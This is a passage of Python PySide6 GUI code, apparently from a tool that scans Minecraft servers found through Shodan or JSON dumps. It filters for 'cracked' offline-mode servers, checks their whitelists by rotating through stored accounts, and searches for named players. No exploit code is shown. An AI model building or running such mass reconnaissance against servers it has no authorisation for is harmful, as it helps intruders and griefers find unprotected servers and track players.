            q_info(self, "Info", "Select items first.")
            return
        reason = ask_reason_with_whitelist(self, "Reason", "Why ignore? (optional)")
        if reason is None:
            self.set_status("Ignore cancelled.")
            return
        for ip in sel:
            add_to_ignore(ip, reason or "")
        self.tree.remove_selected()
        self.set_status(f"Added {len(sel)} to ignore.txt")

    def save_selected(self):
        sel = self._all_selected_ips()
        if not sel:
            q_info(self, "Info", "Select items first.")
            return
        reason = q_ask_string(self, "Reason", "Why save? (optional)")
        for ip in sel:
            add_to_saved(ip, reason or "")
        self.set_status(f"Added {len(sel)} to saved.txt")

    def add_search_selected_to_monitor(self):
        sel = self._all_selected_ips()
        if not sel:
            q_info(self, "Info", "Select items first.")
            return
        added, invalid, duplicates = add_ips_to_monitor_list(sel)
        self.set_status(format_monitor_feedback(added, invalid, duplicates))

    def ignore_scan_selected_from_output(self):
        rows = self._scan_selected_rows()
        if not rows:
            q_info(self, "Info", "Select scan output rows.")
            return
        reason = ask_reason_with_whitelist(self, "Reason", "Why ignore? (optional)")
        if reason is None:
            self.set_status("Ignore cancelled.")
            return
        for ip, *_ in rows:
            add_to_ignore(ip, reason or "")
        self.scan_tree.remove_selected()
        self.set_status(f"Added {len(rows)} to ignore.txt from scan output.")

    def save_scan_selected_from_output(self):
        rows = self._scan_selected_rows()
        if not rows:
            q_info(self, "Info", "Select scan output rows.")
            return
        reason = q_ask_string(self, "Reason", "Why save? (optional)")
        for ip, *_ in rows:
            add_to_saved(ip, reason or "")
        self.set_status(f"Added {len(rows)} to saved.txt from scan output.")

    def add_scan_output_selected_to_monitor(self):
        rows = self._scan_selected_rows()
        if not rows:
            q_info(self, "Info", "Select scan output rows.")
            return
        ips = [row[0] for row in rows]
        added, invalid, duplicates = add_ips_to_monitor_list(ips)
        self.set_status(format_monitor_feedback(added, invalid, duplicates))

    def export_scan_output(self):
        rows = []
        for r in range(self.scan_tree.rowCount()):
            vals = _table_row_values(self.scan_tree, r)
            if vals:
                rows.append(vals)
        if not rows:
            q_info(self, "Info", "No scan output to export.")
            return
        q = self.query_edit.text().strip()
        base = sanitize_query_for_filename((q if q else "minecraft") + "_scan")
        path = q_ask_save(
            self, "Export Shodan Scan Output", f"{base}.txt", "Text files (*.txt)"
        )
        if not path:
            return
        with open(path, "w", encoding="utf-8") as f:
            for row in rows:
                if not row:
                    continue
                ip = row[0]
                motd = row[1] if len(row) > 1 else ""
                players = row[2] if len(row) > 2 else "N/A"
                version = row[3] if len(row) > 3 else "N/A"
                if "/" in str(players):
                    online, maximum = str(players).split("/", 1)
                else:
                    online, maximum = "N", "A"
                f.write(format_result_line(ip, motd, online, maximum, version) + "\n")
        self.set_status(f"Exported {len(rows)} scan rows to {os.path.basename(path)}")

    def search_players(self):
        # Original ShodanTab has no player-search entry; keep identical logic.
        edit = getattr(self, "player_search_edit", None)
        query_raw = (edit.text() if edit is not None else "") or ""
        query = query_raw.strip().lower()
        if not query:
            self.set_status("Enter a player name to search.")
            return
        matches = []
        for r in range(self.scan_tree.rowCount()):
            vals = _table_row_values(self.scan_tree, r)
            if not vals:
                continue
            players_text = vals[-1] if vals else ""
            if isinstance(players_text, str) and query in players_text.lower():
                matches.append(r)
        self.scan_tree.clearSelection()
        if matches:
            # Select all matches (ExtendedSelection)
            for r in matches:
                self.scan_tree.selectionModel().select(
                    self.scan_tree.model().index(r, 0),
                    self.scan_tree.selectionModel().Select
                    | self.scan_tree.selectionModel().Rows,
                )
            self.scan_tree.setCurrentCell(matches[0], 0)
            self.scan_tree.scrollToItem(
                self.scan_tree.item(matches[0], 0)
            ) if self.scan_tree.item(matches[0], 0) else None
            self.set_status(f"Found {len(matches)} match(es) for '{query_raw.strip()}'.")
        else:
            self.set_status(f"No matches for '{query_raw.strip()}'.")

    # ---------- scan row map (ip -> row; Qt rows shift so also search by ip) ----------
    def _find_scan_row(self, ip):
        for r in range(self.scan_tree.rowCount()):
            item = self.scan_tree.item(r, 0)
            if item is not None and item.text() == ip:
                return r
        return None

    def _reset_scan_row_map(self):
        self._scan_row_map = {}

    def _register_scan_row(self, ip, row):
        self._scan_row_map[ip] = row

    def _set_scan_cell(self, row, col, text):
        from PySide6.QtWidgets import QTableWidgetItem

        item = self.scan_tree.item(row, col)
        if item is None:
            item = QTableWidgetItem(str(text))
            self.scan_tree.setItem(row, col, item)
        else:
            item.setText(str(text))

    def _update_scan_row_cracked(self, ip, text):
        row = self._scan_row_map.get(ip)
        if row is None or row >= self.scan_tree.rowCount():
            row = self._find_scan_row(ip)
            if row is None:
                return
            self._scan_row_map[ip] = row
        else:
            # Verify mapping still points at the same ip (rows shift on delete).
            item = self.scan_tree.item(row, 0)
            if item is None or item.text() != ip:
                row = self._find_scan_row(ip)
                if row is None:
                    return
                self._scan_row_map[ip] = row
        vals_len = self.scan_tree.columnCount()
        if vals_len >= 5:
            self._set_scan_cell(row, 4, text)

    def _update_scan_row_whitelist(self, ip, text):
        row = self._scan_row_map.get(ip)
        if row is None or row >= self.scan_tree.rowCount():
            row = self._find_scan_row(ip)
            if row is None:
                return
            self._scan_row_map[ip] = row
        else:
            item = self.scan_tree.item(row, 0)
            if item is None or item.text() != ip:
                row = self._find_scan_row(ip)
                if row is None:
                    return
                self._scan_row_map[ip] = row
        vals_len = self.scan_tree.columnCount()
        if vals_len >= 6:
            self._set_scan_cell(row, 5, text)

    def _remove_scan_row(self, ip):
        row = self._scan_row_map.pop(ip, None)
        if row is None or row >= self.scan_tree.rowCount():
            row = self._find_scan_row(ip)
            if row is None:
                return
        else:
            item = self.scan_tree.item(row, 0)
            if item is None or item.text() != ip:
                row = self._find_scan_row(ip)
                if row is None:
                    return
        self.scan_tree.removeRow(row)
        # Rebuild map since Qt row indices shift after removal.
        rebuilt = {}
        for r in range(self.scan_tree.rowCount()):
            item = self.scan_tree.item(r, 0)
            if item is not None:
                rebuilt[item.text()] = r
        self._scan_row_map = rebuilt

    def _scan_and_show(self, items):
        self.scan_tree.clear_rows()
        self.set_status("Preparing scan...")
        only_cracked = self.only_cracked_cb.isChecked()
        check_whitelist = self.check_whitelist_cb.isChecked()
        # Cracked servers need no account (offline probe, no Mojang auth).
        # Online-mode whitelist probes rotate across all stored accounts.
        account = None
        self.scan_rows = []
        if only_cracked or check_whitelist:
            self._reset_scan_row_map()
            self._cracked_job_id += 1
            self._whitelist_job_id += 1
        else:
            self._scan_row_map.clear()
        current_job = self._cracked_job_id
        whitelist_job = self._whitelist_job_id
        pending_entries = []
        pending_seen = set()
        whitelist_entries = []
        whitelist_seen = set()
        pending_lock = threading.Lock()

        def work():
            try:
                def on_start(ip):
                    self._current_scan_ip = ip
                    self.after(
                        0,
                        lambda ip=ip: self.set_status(
                            f"Currently scanning: {ip} [0/{len(items)}]"
                        ),
                    )

                def on_result(r, line):
                    if not r:
                        return
                    self.scan_rows.append(
                        (
                            r["ip"],
                            display_text(r["motd"], MAX_MOTD_CHARS),
                            f"{r['players']}/{r['max_players']}",
                            display_text(r["version"], MAX_VERSION_CHARS),
                            cracked_display(r.get("cracked")),
                            "Queued" if check_whitelist else "-",
                            format_player_list(r.get("players_sample")),
                        )
                    )

                    if self.only_players_cb.isChecked() and r.get("players", 0) <= 0:
                        return
                    if only_cracked and should_skip_cracked_probe(r):
                        return
                    if not version_filter_allows(
                        r.get("version", ""), self._version_filter_text()
                    ):
                        return

                    cracked_text = cracked_display(r.get("cracked"))
                    whitelist_text = "Queued" if check_whitelist else "-"
                    queue_candidate = None
                    if only_cracked:
                        stored = stored_cracked_verdict(r["ip"])
                        if stored is True:
                            cracked_text = "Yes"
                        elif stored is False:
                            cracked_text = "No"
                        else:
                            cracked_text = "Queued"
                            queue_candidate = r

                    active_players = format_player_list(r.get("players_sample"))
                    vals = (
                        r["ip"],
                        display_text(r["motd"], MAX_MOTD_CHARS),
                        f"{r['players']}/{r['max_players']}",
                        display_text(r["version"], MAX_VERSION_CHARS),
                        cracked_text,
                        whitelist_text,
                        active_players,
                    )

                    def add_row(ip=r["ip"], v=vals):
                        row = self.scan_tree.add_row(v)
                        if only_cracked or check_whitelist:
                            self._register_scan_row(ip, row)

                    self.after(0, add_row)

                    if only_cracked and queue_candidate:
                        with pending_lock:
                            ip = queue_candidate["ip"]
                            if ip not in pending_seen:
                                pending_seen.add(ip)
                                pending_entries.append(queue_candidate)
                    if check_whitelist:
                        with pending_lock:
                            ip = r["ip"]
                            if ip not in whitelist_seen:
                                whitelist_seen.add(ip)
                                whitelist_entries.append(r)

                def on_progress(done, total):
                    ip = self._current_scan_ip or "…"
                    self.after(
                        0,
                        lambda d=done, t=total, ip=ip: self.set_status(
                            f"Currently scanning: {ip} [{d}/{t}]"
                        ),
                    )

                results, online_lines = scan_servers_gui(
                    items,
                    on_start=on_start,
                    on_result=on_result,
                    on_progress=on_progress,
                    record_failures=True,
                )
                self.after(
                    0,
                    lambda: self.set_status(
                        f"Scan complete. Responded: {len(results)}; With 1+: {len(online_lines)}"
                    ),
                )

                if only_cracked:
                    with pending_lock:
                        verify_entries = list(pending_entries)

                    def handle_update(entry, result, message, already_known):
                        if current_job != self._cracked_job_id:
                            return
                        ip = entry.get("ip")

                        def ui():
                            if already_known or result is True:
                                label = "Yes"
                                self._update_scan_row_cracked(ip, label)
                            else:
                                self._remove_scan_row(ip)

                        self.after(0, ui)

                    def handle_progress(done, total):
                        if current_job != self._cracked_job_id:
                            return
                        if done < total:
                            self.after(
                                0,
                                lambda d=done, t=total: self.set_status(
                                    f"Verifying cracked servers: {d}/{t}"
                                ),
                            )
                        else:
                            def finish():
                                remaining = self.scan_tree.rowCount()
                                self.set_status(
                                    f"Cracked verification complete. Showing {remaining} server(s)."
                                )

                            self.after(0, finish)

                    run_cracked_verifier_async(
                        verify_entries, handle_update, progress_cb=handle_progress
                    )
                if check_whitelist:
                    with pending_lock:
                        verify_whitelist = list(whitelist_entries)

                    def handle_whitelist_update(entry, result, message):
                        if whitelist_job != self._whitelist_job_id:
                            return
                        ip = entry.get("ip")
                        cracked = bool(entry.get("offline_accepted"))

                        def ui():
                            label = whitelist_result_label(result, message)
                            self._update_scan_row_whitelist(ip, label)
                            if cracked:
                                self._update_scan_row_cracked(ip, "Yes")

                        self.after(0, ui)

                    def handle_whitelist_progress(done, total):
                        if whitelist_job != self._whitelist_job_id:
                            return
                        if done < total:
                            self.after(
                                0,
                                lambda d=done, t=total: self.set_status(
                                    f"Checking whitelist: {d}/{t}"
                                ),
                            )
                        else:
                            self.after(
                                0,
                                lambda: self.set_status(
                                    f"Whitelist check complete for {total} server(s)."
                                ),
                            )

                    run_whitelist_verifier_async(
                        verify_whitelist,
                        account,
                        handle_whitelist_update,
                        progress_cb=handle_whitelist_progress,
                    )
                if self.scan_rows:
                    self.after(
                        0,
                        lambda rows=list(self.scan_rows): self._update_version_filter_choices(
                            rows
                        ),
                    )
            except Exception as e:
                self.after(0, lambda: self.set_status(f"Scan failed: {e}"))

        threading.Thread(target=work, daemon=True).start()

    def scan_selected(self):
        sel = self._all_selected_ips()
        if not sel:
            q_info(self, "Info", "Select items in the table.")
            return
        self._scan_and_show(sel)

    def scan_all(self):
        if not self.results:
            q_info(self, "Info", "Run a search first.")
            return
        all_ips = [row[0] for row in self.results]
        self._scan_and_show(all_ips)

    def copy_selected(self):
        sel = self._all_selected_ips()
        if not sel:
            q_info(self, "Info", "Select items first.")
            return
        QApplication.clipboard().setText("\n".join(sel))
        self.set_status(f"Copied {len(sel)} IP(s).")

    def export_search_results(self):
        if not self.results:
            q_info(self, "Info", "No search results to export.")
            return
        q = self.query_edit.text().strip()
        base = sanitize_query_for_filename(q if q else "minecraft")
        path = q_ask_save(
            self, "Export Shodan Search Results", f"{base}.txt", "Text files (*.txt)"
        )
        if not path:
            return
        with open(path, "w", encoding="utf-8") as f:
            for (ip, motd, players, version) in self.results:
                if "/" in players:
                    online, maximum = players.split("/", 1)
                else:
                    online, maximum = "N", "A"
                f.write(format_result_line(ip, motd, online, maximum, version) + "\n")
        self.set_status(f"Exported {len(self.results)} rows to {os.path.basename(path)}")


# ===== Qt port section: qt_json (PySide6, 1:1 behavior) =====
"""PySide6 port of JSONTab (scanner.py lines 7371-8041). 1:1 logic port."""
import os
import threading

from PySide6.QtCore import Qt, QTimer
from PySide6.QtWidgets import (
    QApplication,
    QCheckBox,
    QComboBox,
    QFileDialog,
    QHBoxLayout,
    QInputDialog,
    QLabel,
    QLineEdit,
    QMessageBox,
    QPushButton,
    QSplitter,
    QTableWidget,
    QTableWidgetItem,
    QVBoxLayout,
    QWidget,
)



class JSONTab(QWidget, QtBaseMixin):
    def __init__(self, master=None):
        super().__init__(master)
        self._in_ignore = False
        self.json_entries = []
        self.all_rows = []
        self._loaded_json_path = None
        self.scan_rows = []
        self._version_filter_value = "All versions"
        self._build_ui()
        self._current_scan_ip = None
        self._scan_row_map = {}
        self._cracked_job_id = 0
        self._whitelist_job_id = 0
        self.search_rows = []  # list[tuple(ip,motd,players,version)]
        default_path = self.file_entry.text().strip()
        if default_path and os.path.exists(default_path):
            self.load_json_file(default_path)

    # -- after unchanged (from QtBaseMixin via QTimer.singleShot) --

    def _build_ui(self):
        root = QVBoxLayout(self)

        bar = QHBoxLayout()
        root.addLayout(bar)

        self.file_entry = QLineEdit()
        self.file_entry.setText(DEFAULT_JSONL_FILE)
        self.file_entry.setMinimumWidth(300)
        bar.addWidget(self.file_entry)
        self.import_btn = QPushButton("Import .json")
        self.import_btn.clicked.connect(self.pick_json)
        bar.addWidget(self.import_btn)

        self.query_entry = QLineEdit()
        self.query_entry.setMinimumWidth(300)
        self.query_entry.returnPressed.connect(self.search)
        bar.addWidget(self.query_entry)
        self.search_btn = QPushButton("Search")
        self.search_btn.clicked.connect(self.search)
        bar.addWidget(self.search_btn)
        self.export_search_btn = QPushButton("Export Search…")
        self.export_search_btn.clicked.connect(self.export_search_results)
        bar.addWidget(self.export_search_btn)
        bar.addWidget(QLabel("Version:"))
        self.version_filter_combo = QComboBox()
        self.version_filter_combo.setEditable(True)
        self.version_filter_combo.addItem("All versions")
        self.version_filter_combo.setCurrentText("All versions")
        self.version_filter_combo.currentTextChanged.connect(self._on_version_filter_changed)
        self.version_filter_combo.editTextChanged.connect(self._on_version_filter_changed)
        bar.addWidget(self.version_filter_combo)

        pane = QSplitter()
        pane.setOrientation(Qt.Vertical)
        root.addWidget(pane, 1)

        mid = QWidget()
        mid_layout = QHBoxLayout(mid)
        mid_layout.setContentsMargins(0, 0, 0, 0)

        self.search_tree = ResultTable(("ip", "motd", "players", "version"), mid)
        mid_layout.addWidget(self.search_tree, 1)
        try:
            _get_icon_manager().attach_to_tree(self.search_tree)
        except Exception:
            pass


        right = QWidget()
        right_layout = QVBoxLayout(right)
        self.copy_ip_btn = QPushButton("Copy IP(s)")
        self.copy_ip_btn.clicked.connect(self.copy_ip)
        right_layout.addWidget(self.copy_ip_btn)
        self.add_ignore_btn = QPushButton("Add to Ignore")
        self.add_ignore_btn.clicked.connect(self.add_ignore)
        right_layout.addWidget(self.add_ignore_btn)
        self.add_saved_btn = QPushButton("Add to Saved")
        self.add_saved_btn.clicked.connect(self.add_saved)
        right_layout.addWidget(self.add_saved_btn)
        self.add_monitor_btn = QPushButton("Add to Monitor")
        self.add_monitor_btn.clicked.connect(self.add_search_selected_to_monitor)
        right_layout.addWidget(self.add_monitor_btn)
        self.scan_selected_btn = QPushButton("Scan Selected")
        self.scan_selected_btn.clicked.connect(self.scan_selected)
        right_layout.addWidget(self.scan_selected_btn)
        self.scan_all_btn = QPushButton("Scan All")
        self.scan_all_btn.clicked.connect(self.scan_all)
        right_layout.addWidget(self.scan_all_btn)
        self.only_players_check = QCheckBox("Only players > 0")
        self.only_players_check.setChecked(True)
        right_layout.addWidget(self.only_players_check)
        self.only_cracked_check = QCheckBox("Only cracked servers")
        self.only_cracked_check.setChecked(False)
        right_layout.addWidget(self.only_cracked_check)
        self.check_whitelist_check = QCheckBox("Check whitelist")
        self.check_whitelist_check.setChecked(False)
        right_layout.addWidget(self.check_whitelist_check)
        right_layout.addStretch(1)
        mid_layout.addWidget(right)
        pane.addWidget(mid)

        out = QWidget()
        out_layout = QVBoxLayout(out)
        out_layout.setContentsMargins(0, 0, 0, 0)
        out_layout.addWidget(QLabel("Scan Output (select to copy/save/ignore):"))
        self.scan_tree = ResultTable(
            ("ip", "motd", "players", "version", "cracked", "whitelist", "active_players"), out
        )
        out_layout.addWidget(self.scan_tree, 1)
        try:
            _get_icon_manager().attach_to_tree(self.scan_tree)
        except Exception:
            pass

        pane.addWidget(out)
        pane.setSizes([400, 300])

        footer = QHBoxLayout()
        root.addLayout(footer)
        self.copy_scan_btn = QPushButton("Copy IP(s)")
        self.copy_scan_btn.clicked.connect(self.copy_scan_selected)
        footer.addWidget(self.copy_scan_btn)
        self.ignore_scan_btn = QPushButton("Add to Ignore")
        self.ignore_scan_btn.clicked.connect(self.ignore_scan_selected)
        footer.addWidget(self.ignore_scan_btn)
        self.save_scan_btn = QPushButton("Add to Saved")
        self.save_scan_btn.clicked.connect(self.save_scan_selected)
        footer.addWidget(self.save_scan_btn)
        self.monitor_scan_btn = QPushButton("Add to Monitor")
        self.monitor_scan_btn.clicked.connect(self.add_scan_output_selected_to_monitor)
        footer.addWidget(self.monitor_scan_btn)
        self.export_scan_btn = QPushButton("Export Scan…")
        self.export_scan_btn.clicked.connect(self.export_scan_output)
        footer.addWidget(self.export_scan_btn)
        self.check_whitelist_btn = QPushButton("Check Whitelist")
        self.check_whitelist_btn.clicked.connect(lambda: check_selected_whitelist(self, self.scan_tree))
        footer.addWidget(self.check_whitelist_btn)
        self.player_search_entry = QLineEdit()
        self.player_search_entry.setMaximumWidth(150)
        self.player_search_entry.returnPressed.connect(self.search_players)
        footer.addWidget(self.player_search_entry)
        self.find_player_btn = QPushButton("Find Player")
        self.find_player_btn.clicked.connect(self.search_players)
        footer.addWidget(self.find_player_btn)

        self.status_label = QLabel("Ready.")
        root.addWidget(self.status_label)

    def set_status(self, msg):
        self.status_label.setText(msg)

    def _on_version_filter_changed(self, *args):
        self._populate_search_tree(self.search_rows)

    def _version_filter_text(self):
        return self.version_filter_combo.currentText() or "All versions"

    def _update_version_filter_choices(self, rows):
        choices = collect_version_options(rows)
        current = self._version_filter_text() or "All versions"
        self.version_filter_combo.blockSignals(True)
        try:
            self.version_filter_combo.clear()
            self.version_filter_combo.addItems(choices)
            if current not in choices:
                current = "All versions"
            self.version_filter_combo.setCurrentText(current)
        finally:
            self.version_filter_combo.blockSignals(False)

    def _populate_search_tree(self, rows):
        self.search_tree.clear_rows()
        for ip, motd, players, version in rows:
            if version_filter_allows(version, self._version_filter_text()):
                self.search_tree.add_row((ip, motd, players, version))

    def _load_json_data(self, path):
        entries = load_json_entries(path)
        rows = json_entries_to_rows(entries)
        return entries, rows

    def load_json_file(self, path):
        if not path:
            return
        self._populate_search_tree([])
        self.set_status("Loading JSON…")

        def work():
            try:
                entries, rows = self._load_json_data(path)

                def update():
                    self.json_entries = entries
                    self.all_rows = rows
                    self.search_rows = list(rows)
                    self.scan_rows = []
                    self._loaded_json_path = path
                    self._update_version_filter_choices(rows)
                    self._populate_search_tree(rows)
                    self.set_status(f"Loaded {len(rows)} entries from {os.path.basename(path)}.")
                self.after(0, update)
            except Exception as e:
                self.after(0, lambda: self.set_status(f"Load failed: {e}"))
        threading.Thread(target=work, daemon=True).start()

    def pick_json(self):
        path, _ = QFileDialog.getOpenFileName(self, "Pick JSON Lines", "", "JSON/JSONL (*.json *.jsonl *.*)")
        if path:
            self.file_entry.setText(path)
            self.load_json_file(path)

    def search(self):
        file_path = self.file_entry.text().strip()
        query = self.query_entry.text().strip()
        status_msg = "Searching..." if query else "Loading data..."
        self.set_status(status_msg)
        self._populate_search_tree([])

        def work():
            try:
                if not self.json_entries or self._loaded_json_path != file_path:
                    entries, rows = self._load_json_data(file_path)
                    self.json_entries = entries
                    self.all_rows = rows
                    self._loaded_json_path = file_path
                if not query:
                    rows = json_entries_to_rows(self.json_entries)
                    self.all_rows = rows
                    result_message = f"Showing all {len(rows)} entrie(s)."
                else:
                    filtered = filter_entries_JSON(self.json_entries, query)
                    rows = []
                    seen = set()
                    for line in filtered:
                        ip, motd, players, version = parse_formatted_line(line)
                        ip = get_ip_only(ip)
                        if not is_valid_ip_port(ip) or is_ignored(ip) or ip in seen:
                            continue
                        rows.append((ip, motd, players, version))
                        seen.add(ip)
                    result_message = f"{len(rows)} result(s)."

                def update():
                    self.search_rows = list(rows)
                    self.scan_rows = []
                    if not query:
                        self.all_rows = list(rows)
                    self._update_version_filter_choices(rows)
                    self._populate_search_tree(rows)
                    self.set_status(result_message)
                self.after(0, update)
            except FileNotFoundError:
                self.after(0, lambda: self.set_status(f"File not found: {file_path}"))
            except Exception as e:
                self.after(0, lambda: self.set_status(f"Search failed: {e}"))
        threading.Thread(target=work, daemon=True).start()

    def _search_selected_rows(self):
        return [tuple(r) for r in self.search_tree.selected_rows()]

    def _search_selected_ips(self):
        return [row[0] for row in self._search_selected_rows() if row]

    def _all_selected_ips(self):
        ips = self._search_selected_ips()
        for row in self._scan_selected_rows():
            if row:
                ips.append(row[0])
        seen = []
        for ip in ips:
            if ip not in seen:
                seen.append(ip)
        return seen

    def copy_ip(self):
        ips = self._all_selected_ips()
        if not ips:
            QMessageBox.information(self, "Info", "Select items first.")
            return
        QApplication.clipboard().setText("\n".join(ips))
        self.set_status(f"Copied {len(ips)} IP(s).")

    def add_ignore(self):
        if self._in_ignore:
            return
        rows = self._search_selected_rows()
        if not rows:
            QMessageBox.information(self, "Info", "Select items first.")
            return
        reason = ask_reason_with_whitelist(self, "Reason", "Why ignore? (optional)")
        if reason is None:
            self.set_status("Ignore cancelled.")
            return
        self._in_ignore = True
        try:
            for (ip, *_rest) in rows:
                add_to_ignore(ip, reason or "")
            self.search_tree.remove_selected()
            self.set_status(f"Added {len(rows)} to ignore.txt")
        finally:
            self._in_ignore = False

    def add_saved(self):
        rows = self._search_selected_rows()
        if not rows:
            QMessageBox.information(self, "Info", "Select items first.")
            return
        reason, ok = QInputDialog.getText(self, "Reason", "Why save? (optional)")
        if not ok:
            reason = ""
        for (ip, *_rest) in rows:
            add_to_saved(ip, reason or "")
        self.set_status(f"Added {len(rows)} to saved.txt")

    def add_search_selected_to_monitor(self):
        ips = self._all_selected_ips()
        if not ips:
            QMessageBox.information(self, "Info", "Select items first.")
            return
        added, invalid, duplicates = add_ips_to_monitor_list(ips)
        self.set_status(format_monitor_feedback(added, invalid, duplicates))

    def add_search_selected_to_monitor(self):
        rows = self._search_selected_rows()
        if not rows:
            QMessageBox.information(self, "Info", "Select items first.")
            return
        ips = [row[0] for row in rows]
        added, invalid, duplicates = add_ips_to_monitor_list(ips)
        self.set_status(format_monitor_feedback(added, invalid, duplicates))

    # ---- JSON scan-output helpers ----
    def _scan_selected_rows(self):
        return [tuple(r) for r in self.scan_tree.selected_rows()]

    def search_players(self):
        query_raw = self.player_search_entry.text() or ""
        query = query_raw.strip().lower()
        if not query:
            self.set_status("Enter a player name to search.")
            return
        matches = self.scan_tree.find_rows_containing(len(self.scan_tree._columns) - 1, query)
        self.scan_tree.clearSelection()
        if matches:
            self.scan_tree.select_rows(matches)
            r0 = self.scan_tree.row_index(matches[0])
            if r0 >= 0:
                self.scan_tree.setCurrentCell(r0, 0)
                self.scan_tree.scroll_to(matches[0])
            self.set_status(f"Found {len(matches)} match(es) for '{query_raw.strip()}'.")
        else:
            self.set_status(f"No matches for '{query_raw.strip()}'.")
    def _reset_scan_row_map(self):
        self._scan_row_map = {}

    def _register_scan_row(self, ip, iid):
        self._scan_row_map[ip] = iid

    def _update_scan_row_cracked(self, ip, text):
        iid = self._scan_row_map.get(ip)
        if iid is None:
            return
        vals = list(self.scan_tree.row_values(iid))
        if len(vals) >= 5:
            self.scan_tree.set_cell(iid, 4, text)

    def _update_scan_row_whitelist(self, ip, text):
        iid = self._scan_row_map.get(ip)
        if iid is None:
            return
        vals = list(self.scan_tree.row_values(iid))
        if len(vals) >= 6:
            self.scan_tree.set_cell(iid, 5, text)

    def _remove_scan_row(self, ip):
        iid = self._scan_row_map.pop(ip, None)
        if iid is not None:
            try:
                self.scan_tree.remove_rows([iid])
            except Exception:
                pass
            # Rebuild map since row indices shifted
            self._rebuild_scan_row_map()

    def _rebuild_scan_row_map(self):
        new_map = {}
        for r in range(self.scan_tree.rowCount()):
            vals = self.scan_tree.row_values(r)
            if vals:
                new_map[vals[0]] = r
        # Keep only previously tracked IPs
        self._scan_row_map = {ip: new_map[ip] for ip in list(self._scan_row_map) if ip in new_map}
        # Also include any rows (harmless superset for updates)
        for ip, r in new_map.items():
            if ip not in self._scan_row_map:
                self._scan_row_map[ip] = r

    def _scan_and_show(self, items):
        self.scan_tree.clear_rows()
        self.set_status("Preparing scan...")
        only_cracked = self.only_cracked_check.isChecked()
        check_whitelist = self.check_whitelist_check.isChecked()
        # Cracked servers need no account (offline probe, no Mojang auth).
        # Online-mode whitelist probes rotate across all stored accounts.
        account = None
        self.scan_rows = []
        if only_cracked or check_whitelist:
            self._reset_scan_row_map()
            self._cracked_job_id += 1
            self._whitelist_job_id += 1
        else:
            self._scan_row_map.clear()
        current_job = self._cracked_job_id
        whitelist_job = self._whitelist_job_id
        pending_entries = []
        pending_seen = set()
        whitelist_entries = []
        whitelist_seen = set()
        pending_lock = threading.Lock()

        def work():
            try:
                total = len(items)

                def on_start(ip):
                    self._current_scan_ip = ip
                    self.after(0, lambda ip=ip: self.set_status(f"Currently scanning: {ip} [0/{total}]"))

                def on_result(r, line):
                    if not r:
                        return
                    self.scan_rows.append((
                        r['ip'],
                        display_text(r['motd'], MAX_MOTD_CHARS),
                        f"{r['players']}/{r['max_players']}",
                        display_text(r['version'], MAX_VERSION_CHARS),
                        cracked_display(r.get('cracked')),
                        "Queued" if check_whitelist else "-",
                        format_player_list(r.get('players_sample'))
                    ))

                    if self.only_players_check.isChecked() and r.get('players', 0) <= 0:
                        return
                    if only_cracked and should_skip_cracked_probe(r):
                        return
                    if not version_filter_allows(r.get("version", ""), self._version_filter_text()):
                        return

                    cracked_text = cracked_display(r.get('cracked'))
                    whitelist_text = "Queued" if check_whitelist else "-"
                    queue_candidate = None
                    if only_cracked:
                        stored = stored_cracked_verdict(r['ip'])
                        if stored is True:
                            cracked_text = "Yes"
                        elif stored is False:
                            cracked_text = "No"
                        else:
                            cracked_text = "Queued"
                            queue_candidate = r

                    active_players = format_player_list(r.get('players_sample'))
                    vals = (
                        r['ip'],
                        display_text(r['motd'], MAX_MOTD_CHARS),
                        f"{r['players']}/{r['max_players']}",
                        display_text(r['version'], MAX_VERSION_CHARS),
                        cracked_text,
                        whitelist_text,
                        active_players
                    )

                    def add_row(ip=r['ip'], v=vals):
                        iid = self.scan_tree.add_row(v)
                        if only_cracked or check_whitelist:
                            self._register_scan_row(ip, iid)
                    self.after(0, add_row)

                    if only_cracked and queue_candidate:
                        with pending_lock:
                            ip = queue_candidate['ip']
                            if ip not in pending_seen:
                                pending_seen.add(ip)
                                pending_entries.append(queue_candidate)
                    if check_whitelist:
                        with pending_lock:
                            ip = r['ip']
                            if ip not in whitelist_seen:
                                whitelist_seen.add(ip)
                                whitelist_entries.append(r)

                def on_progress(done, total):
                    ip = self._current_scan_ip or "…"
                    self.after(0, lambda d=done, t=total, ip=ip:
                               self.set_status(f"Currently scanning: {ip} [{d}/{t}]"))

                results, online_lines = scan_servers_gui(
                    items,
                    on_start=on_start,
                    on_result=on_result,
                    on_progress=on_progress,
                    record_failures=True,
                )
                self.after(0, lambda: self.set_status(f"Scan complete. Responded: {len(results)}; With 1+: {len(online_lines)}"))
                if only_cracked:
                    with pending_lock:
                        verify_entries = list(pending_entries)

                    def handle_update(entry, result, message, already_known):
                        if current_job != self._cracked_job_id:
                            return
                        ip = entry.get("ip")

                        def ui():
                            if already_known or result is True:
                                label = "Yes"
                                self._update_scan_row_cracked(ip, label)
                            else:
                                self._remove_scan_row(ip)
                        self.after(0, ui)

                    def handle_progress(done, total):
                        if current_job != self._cracked_job_id:
                            return
                        if done < total:
                            self.after(0, lambda d=done, t=total:
                                       self.set_status(f"Verifying cracked servers: {d}/{t}"))
                        else:
                            def finish():
                                remaining = self.scan_tree.rowCount()
                                self.set_status(f"Cracked verification complete. Showing {remaining} server(s).")
                            self.after(0, finish)
                    run_cracked_verifier_async(verify_entries, handle_update, progress_cb=handle_progress)
                if check_whitelist:
                    with pending_lock:
                        verify_whitelist = list(whitelist_entries)

                    def handle_whitelist_update(entry, result, message):
                        if whitelist_job != self._whitelist_job_id:
                            return
                        ip = entry.get("ip")
                        cracked = bool(entry.get("offline_accepted"))

                        def ui():
                            label = whitelist_result_label(result, message)
                            self._update_scan_row_whitelist(ip, label)
                            if cracked:
                                self._update_scan_row_cracked(ip, "Yes")
                        self.after(0, ui)

                    def handle_whitelist_progress(done, total):
                        if whitelist_job != self._whitelist_job_id:
                            return
                        if done < total:
                            self.after(0, lambda d=done, t=total:
                                       self.set_status(f"Checking whitelist: {d}/{t}"))
                        else:
                            self.after(0, lambda:
                                       self.set_status(f"Whitelist check complete for {total} server(s)."))
                    run_whitelist_verifier_async(verify_whitelist, account, handle_whitelist_update, progress_cb=handle_whitelist_progress)
                if self.scan_rows:
                    self.after(0, lambda rows=list(self.scan_rows): self._update_version_filter_choices(rows))
            except Exception as e:
                self.after(0, lambda: self.set_status(f"Scan failed: {e}"))

        threading.Thread(target=work, daemon=True).start()

    def scan_selected(self):
        ips = self._all_selected_ips()
        if not ips:
            QMessageBox.information(self, "Info", "Select items first.")
            return
        self._scan_and_show(ips)

    def scan_all(self):
        if not self.search_rows:
            QMessageBox.information(self, "Info", "Run a search first.")
            return
